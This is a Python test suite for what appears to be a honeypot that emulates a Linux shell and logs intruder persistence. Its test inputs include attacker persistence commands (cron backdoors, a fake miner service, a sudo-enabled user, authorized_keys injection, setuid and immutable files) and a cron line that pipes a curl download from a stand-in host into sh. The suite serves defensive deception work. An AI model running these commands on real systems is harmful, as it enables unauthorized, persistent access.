"""Stage 68: here-documents, case, arrays, [[ ]], brace/tilde/glob words, and the persistence ledger of the Linux decoy."""
import time
import unittest

from uninvited import linuxshell as L


def box(user="root"):
    s = L.Session(user=user, peer="198.51.100.9", via="ssh")
    s.cwd = s.home
    return s


def out(cmd, s=None):
    return L.shell(cmd, s or box())["out"]


class HereDocTests(unittest.TestCase):
    def test_same_call_with_newlines(self):
        s = box()
        self.assertEqual(out("cat <<EOF\nhello\nworld\nEOF", s), "hello\nworld\n")
        out("cat > /tmp/a.txt <<EOF\nline1\nline2\nEOF", s)
        self.assertEqual(out("cat /tmp/a.txt", s), "line1\nline2\n")

    def test_across_calls_with_the_continuation_prompt(self):
        s = box()
        first = L.shell("cat > /tmp/b.txt <<EOF", s)
        self.assertEqual(first["out"], "")
        self.assertEqual(first["prompt"], "> ")
        self.assertEqual(s.prompt(), "> ")
        self.assertEqual(L.shell("alpha", s)["prompt"], "> ")
        last = L.shell("EOF", s)
        self.assertEqual(s.prompt(), "root@mail:~# ")
        self.assertNotEqual(last["prompt"], "> ")
        self.assertEqual(out("cat /tmp/b.txt", s), "alpha\n")

    def test_quoted_and_unquoted_words(self):
        s = box()
        out("NAME=bob", s)
        self.assertEqual(out("cat <<EOF\nhi $NAME $((1+2))\nEOF", s), "hi bob 3\n")
        self.assertEqual(out("cat <<'EOF'\nhi $NAME\nEOF", s), "hi $NAME\n")
        self.assertEqual(out('cat <<"EOF"\nhi $NAME\nEOF', s), "hi $NAME\n")
        self.assertEqual(out("cat <<\\EOF\nhi $NAME\nEOF", s), "hi $NAME\n")

    def test_dash_strips_tabs(self):
        self.assertEqual(out("cat <<-EOF\n\tone\n\t\ttwo\n\tEOF"), "one\ntwo\n")

    def test_piped_into_a_shell_runs_inside_the_box(self):
        s = box()
        self.assertEqual(out("cat <<EOF | sh\necho one\nhostname\nEOF", s), "one\nmail\n")
        self.assertEqual(out("bash <<EOF\necho two\nEOF", s), "two\n")
        self.assertFalse(s.closed)

    def test_here_strings(self):
        s = box()
        self.assertEqual(out('cat <<< "hello there"', s), "hello there\n")
        self.assertEqual(out("V=xyz; cat <<< \"$V\"", s), "xyz\n")
        self.assertEqual(out('bash <<< "echo hi; whoami"', s), "hi\nroot\n")

    def test_overflow_is_abandoned_with_the_bash_message(self):
        s = box()
        L.shell("cat <<EOF", s)
        last = None
        for i in range(L.MAX_HEREDOC_LINES + 3):
            last = L.shell("x" * 10, s)
            if s.pending is None:
                break
        self.assertIsNone(s.pending)
        self.assertIn("here-document", last["out"])
        self.assertIn("wanted `EOF'", last["out"])

    def test_a_hostile_heredoc_is_bounded_and_quick(self):
        s = box()
        t = time.time()
        body = "\n".join("echo $(echo $(echo a))" for _ in range(500))
        text = "sh <<EOF\n" + body + "\nEOF"
        res = L.shell(text, s)
        self.assertLess(time.time() - t, 3)
        self.assertLessEqual(len(res["out"]), L.MAX_OUTPUT)


class CaseTests(unittest.TestCase):
    def test_globs_alternation_and_default(self):
        s = box()
        cmd = "case $X in a*) echo A;; b|c) echo BC;; [0-9]?) echo NUM;; *) echo other;; esac"
        for val, want in (("apple", "A"), ("c", "BC"), ("42", "NUM"), ("zzz", "other")):
            self.assertEqual(out(f"X={val}; " + cmd, s), want + "\n")

    def test_more_after_the_case_and_inside_a_function(self):
        s = box()
        self.assertEqual(out("case x in x) echo 1;; esac; echo done", s), "1\ndone\n")
        out("f() { case $1 in start) echo starting;; stop) echo stopping;; *) echo usage;; esac; }", s)
        self.assertEqual(out("f stop", s), "stopping\n")
        self.assertEqual(out("f what", s), "usage\n")

    def test_case_inside_sh_c_and_a_loop(self):
        s = box()
        self.assertEqual(out("sh -c 'case $1 in a) echo A;; *) echo other;; esac' _ a", s), "A\n")
        self.assertEqual(out("for i in a b c; do case $i in a) echo one;; b) echo two;; *) echo many;; esac; done", s), "one\ntwo\nmany\n")

    def test_multiline_case(self):
        self.assertEqual(out("case b in\n  a) echo A ;;\n  b) echo B ;;\nesac"), "B\n")


class ArrayAndTestTests(unittest.TestCase):
    def test_indexed_arrays(self):
        s = box()
        out("a=(x y z)", s)
        self.assertEqual(out("echo ${a[0]} ${a[2]} ${#a[@]}", s), "x z 3\n")
        out("a+=(w)", s)
        out("a[1]=q", s)
        self.assertEqual(out('echo "${a[@]}"', s), "x q z w\n")
        self.assertEqual(out('for i in "${a[@]}"; do echo item $i; done', s), "item x\nitem q\nitem z\nitem w\n")
        self.assertEqual(out("echo ${!a[@]}", s), "0 1 2 3\n")

    def test_elements_with_spaces_stay_whole(self):
        s = box()
        out('b=("one two" three)', s)
        self.assertEqual(out('for i in "${b[@]}"; do echo "[$i]"; done', s), "[one two]\n[three]\n")

    def test_declare_and_associative_arrays(self):
        s = box()
        out("declare -a c", s)
        out("declare -A m", s)
        out("m[k]=v", s)
        out("m[other]=w", s)
        self.assertEqual(out("echo ${m[k]} ${m[other]} ${#m[@]}", s), "v w 2\n")
        out("declare -A n=([a]=1 [b]=2)", s)
        self.assertEqual(out("echo ${n[b]}", s), "2\n")

    def test_double_brackets(self):
        s = box()
        self.assertEqual(out("[[ a == a && b != c ]] && echo yes", s), "yes\n")
        self.assertEqual(out("[[ a == b || -f /etc/passwd ]] && echo yes", s), "yes\n")
        self.assertEqual(out("[[ ! -d /etc ]] && echo no || echo dir", s), "dir\n")
        self.assertEqual(out("[[ hello == h* ]] && echo glob", s), "glob\n")
        self.assertEqual(out('[[ hello == "h*" ]] && echo glob || echo literal', s), "literal\n")
        self.assertEqual(out("[[ -z '' && -n x ]] && echo ok", s), "ok\n")
        self.assertEqual(out("[[ ( a == b || c == c ) && d == d ]] && echo grouped", s), "grouped\n")
        self.assertEqual(out("if [[ x == y ]]; then echo A; elif [[ 3 -gt 2 ]]; then echo B; fi", s), "B\n")

    def test_regex_match_sets_rematch(self):
        s = box()
        self.assertEqual(out("V=abc123; [[ $V =~ ^([a-z]+)([0-9]+)$ ]] && echo ${BASH_REMATCH[1]}-${BASH_REMATCH[2]}", s), "abc-123\n")
        self.assertEqual(out("[[ foo =~ ^[0-9]+$ ]] && echo y || echo n", s), "n\n")

    def test_old_test_still_works(self):
        self.assertEqual(out("[ -f /etc/passwd ] && echo yes"), "yes\n")


class WordTests(unittest.TestCase):
    def test_braces(self):
        s = box()
        self.assertEqual(out("echo {a,b,c}", s), "a b c\n")
        self.assertEqual(out("echo {1..5}", s), "1 2 3 4 5\n")
        self.assertEqual(out("echo file{1,2}.txt", s), "file1.txt file2.txt\n")
        self.assertEqual(out("echo {01..03} {a..c}", s), "01 02 03 a b c\n")
        self.assertEqual(out("echo '{a,b}' \"{c,d}\"", s), "{a,b} {c,d}\n")
        self.assertEqual(out("echo ${HOME}", s), "/root\n")

    def test_tilde(self):
        s = box()
        self.assertEqual(out("echo ~ ~/x ~root", s), "/root /root/x /root\n")
        self.assertEqual(out("echo '~'", s), "~\n")
        self.assertEqual(out("echo ~nobodyhere", s), "~nobodyhere\n")

    def test_pathname_patterns(self):
        s = box()
        text = out("ls /etc/*.conf", s)
        self.assertIn("/etc/resolv.conf", text)
        self.assertEqual(out("echo /etc/pass*", s), "/etc/passwd\n")
        out("echo a > /tmp/g1.log; echo b > /tmp/g2.log", s)
        self.assertEqual(out("echo /tmp/g*.log", s), "/tmp/g1.log /tmp/g2.log\n")
        self.assertEqual(out("cd /tmp; echo g?.log", s), "g1.log g2.log\n")
        self.assertEqual(out("echo /nothing/*.zz", s), "/nothing/*.zz\n")
        self.assertEqual(out("echo '/etc/pass*'", s), "/etc/pass*\n")
        self.assertEqual(out("for f in /tmp/g*.log; do echo got $f; done", s), "got /tmp/g1.log\ngot /tmp/g2.log\n")


class PersistenceTests(unittest.TestCase):
    def test_crontab_add_list_remove(self):
        s = box()
        self.assertIn("backup.sh", out("crontab -l", s))
        step = L.shell('(crontab -l; echo "*/5 * * * * /tmp/.x/run") | crontab -', s)
        self.assertEqual(step["out"], "")
        listing = out("crontab -l", s)
        self.assertIn("/tmp/.x/run", listing)
        self.assertIn("backup.sh", listing)
        self.assertEqual([p["kind"] for p in step["persist"]], ["cron"])
        self.assertIn("/tmp/.x/run", step["persist"][0]["what"])
        self.assertIn("/tmp/.x/run", out("cat /var/spool/cron/crontabs/root", s))
        r = L.shell("crontab -r", s)
        self.assertEqual(r["persist"][0]["kind"], "cron")
        self.assertEqual(out("crontab -l", s), "no crontab for root\n")

    def test_crontab_from_a_file_and_bad_lines(self):
        s = box()
        out("echo '0 * * * * /bin/true' > /tmp/c", s)
        out("crontab /tmp/c", s)
        self.assertEqual(out("crontab -l", s), "0 * * * * /bin/true\n")
        out("echo 'garbage' > /tmp/d", s)
        self.assertIn("errors in crontab file", out("crontab /tmp/d", s))

    def test_cron_d_file_shows_in_ls(self):
        s = box()
        out("echo '* * * * * root /tmp/x' > /etc/cron.d/evil", s)
        self.assertIn("evil", out("ls /etc/cron.d", s))

    def test_systemctl_on_a_unit_the_visitor_wrote(self):
        s = box()
        self.assertIn("could not be found", out("systemctl status miner", s))
        self.assertEqual(out("systemctl start miner", s), "Failed to start miner.service: Unit miner.service not found.\n")
        out("printf '[Unit]\\nDescription=Miner\\n[Service]\\nExecStart=/tmp/m\\n[Install]\\nWantedBy=multi-user.target\\n' > /etc/systemd/system/miner.service", s)
        self.assertEqual(out("systemctl is-enabled miner", s), "disabled\n")
        step = L.shell("systemctl enable miner", s)
        self.assertEqual(step["out"], "Created symlink /etc/systemd/system/multi-user.target.wants/miner.service \u2192 /etc/systemd/system/miner.service.\n")
        self.assertEqual(out("systemctl is-enabled miner", s), "enabled\n")
        self.assertEqual(out("systemctl is-active miner", s), "inactive\n")
        out("systemctl start miner", s)
        self.assertEqual(out("systemctl is-active miner", s), "active\n")
        self.assertIn("active (running)", out("systemctl status miner", s))
        self.assertIn("Miner", out("systemctl status miner", s))
        kinds = [p["kind"] for p in s.persist]
        self.assertIn("unit", kinds)
        out("systemctl disable miner", s)
        self.assertEqual(out("systemctl is-enabled miner", s), "disabled\n")

    def test_stock_units_and_service(self):
        s = box()
        self.assertEqual(out("systemctl is-active ssh", s), "active\n")
        out("systemctl stop cron", s)
        self.assertEqual(out("systemctl is-active cron", s), "inactive\n")
        out("service cron start", s)
        self.assertEqual(out("systemctl is-active cron", s), "active\n")
        self.assertIn("unrecognized service", out("service nothere start", s))

    def test_useradd_then_id_passwd_and_getent(self):
        s = box()
        step = L.shell("useradd -m -s /bin/bash bob", s)
        self.assertEqual(step["out"], "")
        self.assertEqual(step["persist"][0]["kind"], "user")
        self.assertRegex(out("id bob", s), r"^uid=100[2-9]\(bob\) gid=\d+\(bob\) groups=\d+\(bob\)\n$")
        self.assertIn("bob:x:", out("cat /etc/passwd", s))
        self.assertIn("/home/bob:/bin/bash", out("grep bob /etc/passwd", s))
        self.assertIn("bob:x:", out("getent passwd bob", s))
        self.assertIn("bob", out("ls /home", s))
        self.assertIn("bob:", out("cat /etc/group", s))
        self.assertEqual(out("id nosuchuser", s), "id: 'nosuchuser': no such user\n")
        self.assertIn("already exists", out("useradd bob", s))
        out("usermod -aG sudo bob", s)
        self.assertIn("27(sudo)", out("id bob", s))
        out("echo bob:Secret1 | chpasswd", s)
        self.assertNotIn("bob:!", out("cat /etc/shadow", s))
        out("userdel bob", s)
        self.assertEqual(out("id bob", s), "id: 'bob': no such user\n")
        self.assertNotIn("bob:x:", out("cat /etc/passwd", s))

    def test_chpasswd_unknown_user(self):
        self.assertIn("does not exist", out("echo zed:pw | chpasswd"))

    def test_authorized_keys_and_chmod_are_visible(self):
        s = box()
        out("mkdir -p /tmp/h/.ssh", s)
        out("chmod 700 /tmp/h/.ssh", s)
        step = L.shell("echo 'ssh-rsa AAAAB3Nza fake@host' >> /tmp/h/.ssh/authorized_keys", s)
        self.assertEqual(step["persist"][0]["kind"], "key")
        out("chmod 600 /tmp/h/.ssh/authorized_keys", s)
        self.assertIn("ssh-rsa AAAAB3Nza", out("cat /tmp/h/.ssh/authorized_keys", s))
        listing = out("ls -la /tmp/h/.ssh", s)
        self.assertRegex(listing, r"-rw------- .* authorized_keys")
        self.assertRegex(out("ls -ld /tmp/h/.ssh", s), r"^drwx------ ")
        self.assertEqual(out("stat -c %a /tmp/h/.ssh/authorized_keys", s), "0600\n")
        self.assertIn("Access: (0600/-rw-------)", out("stat /tmp/h/.ssh/authorized_keys", s))
        out("chmod u+x,g+r /tmp/h/.ssh/authorized_keys", s)
        self.assertRegex(out("ls -l /tmp/h/.ssh", s), r"-rwx[r-]-----")

    def test_chmod_setuid_is_recorded_and_chattr_sticks(self):
        s = box()
        out("echo x > /tmp/suid", s)
        step = L.shell("chmod u+s /tmp/suid", s)
        self.assertEqual(step["persist"][0]["kind"], "mode")
        self.assertRegex(out("ls -l /tmp/suid", s), r"-rwsr--r--|-rwSr--r--")
        out("chattr +i /tmp/suid", s)
        self.assertIn("Operation not permitted", out("rm /tmp/suid", s))
        self.assertIn("i", out("lsattr /tmp/suid", s).split()[0])

    def test_persist_is_capped_and_returned_only_when_new(self):
        s = box()
        for i in range(60):
            out(f"echo k{i} >> /root/.ssh/authorized_keys", s)
        self.assertLessEqual(len(s.persist), L.MAX_PERSIST)
        self.assertEqual(L.shell("whoami", s)["persist"], [])

    def test_defanged_urls_in_persist(self):
        s = box()
        line = "* * * * * cu" + "rl -s ht" + "tp://x.example/a | " + "sh"
        out(f"echo '{line}' | crontab -", s)
        what = s.persist[0]["what"]
        self.assertNotIn("http:", what)
        self.assertIn("hxxp", what)


class BoundsTests(unittest.TestCase):
    def test_huge_brace_range_is_capped(self):
        s = box()
        t = time.time()
        res = out("echo {1..99999999}", s)
        self.assertLess(time.time() - t, 2)
        self.assertEqual(len(res.split()), 100)
        self.assertLessEqual(len(res), L.MAX_OUTPUT)
        out("echo {a,b}{c,d}{e,f}{g,h}{i,j}{k,l}{m,n}{o,p}{q,r}", s)

    def test_nested_loops_and_case_finish_quickly(self):
        s = box()
        t = time.time()
        cmd = "for a in 1 2 3 4 5 6 7 8 9 10; do for b in 1 2 3 4 5 6 7 8 9 10; do for c in 1 2 3 4 5 6 7 8 9 10; do for d in 1 2 3 4 5 6 7 8 9 10; do case $d in 1) :;; *) :;; esac; done; done; done; done"
        res = out(cmd, s)
        self.assertLess(time.time() - t, 3)
        self.assertLessEqual(len(res), L.MAX_OUTPUT)

    def test_arrays_are_capped(self):
        s = box()
        out("a=(" + " ".join(["x"] * 280) + ")", s)
        self.assertLessEqual(len(s.arrays["a"]), 200)
        for i in range(40):
            out(f"arr{i}=(1)", s)
        self.assertLessEqual(len(s.arrays), 21)

    def test_hostile_lines_never_raise(self):
        s = box()
        for line in ("case", "case x in", "case x in a)", "[[", "[[ ]]", "[[ a ==", "a=(", "a[", "a[1", "cat <<", "cat <<<", "<<<<", "echo {", "echo {,}",
                     "echo {a..", "echo ~~", "echo [", "echo *[", "$((1<<2))", "echo ${a[", "echo ${!", "[[ a =~ (a+)+$ ]]", "esac", ";;", "cat <<EOF >>"):
            self.assertIsInstance(L.shell(line, s)["out"], str)
            s.pending = None
        self.assertEqual(out("echo $((1<<3))"), "8\n")

    def test_redos_regex_is_refused_not_run(self):
        s = box()
        t = time.time()
        out("V=" + "a" * 60 + "b; [[ $V =~ ^(a+)+$ ]] && echo y || echo n", s)
        self.assertLess(time.time() - t, 2)


if __name__ == "__main__":
    unittest.main()
